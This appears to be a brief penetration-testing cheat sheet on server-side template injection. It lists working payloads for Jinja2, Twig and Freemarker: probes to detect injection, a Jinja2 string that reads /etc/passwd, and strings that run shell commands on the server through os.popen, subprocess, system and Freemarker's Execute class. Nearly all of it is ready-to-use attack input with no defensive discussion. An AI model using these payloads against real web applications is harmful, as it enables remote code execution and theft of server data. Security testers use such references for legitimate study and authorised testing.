# SSTI - Server-Side Template Injection Reference
Tags: SSTI, template injection, Jinja2, Twig, Freemarker, Flask, Django

## Detection
- Inject `{{7*7}}` — if 49 appears, SSTI confirmed

## Jinja2
- File read: `{{config.__class__.__init__.__globals__['os'].popen('cat /etc/passwd').read()}}`
- RCE: `{{''.__class__.__mro__[1].__subclasses__()[<N>]('id',shell=True,stdout=-1).communicate()[0].decode()}}`

## Twig (PHP)
- `{{7*'7'}}` returns 49 (Jinja2) or '7777777' (Twig)
- RCE: `{{['id']|filter('system')}}`

## Freemarker
- `${"freemarker.template.utility.Execute"?new()("id")}`
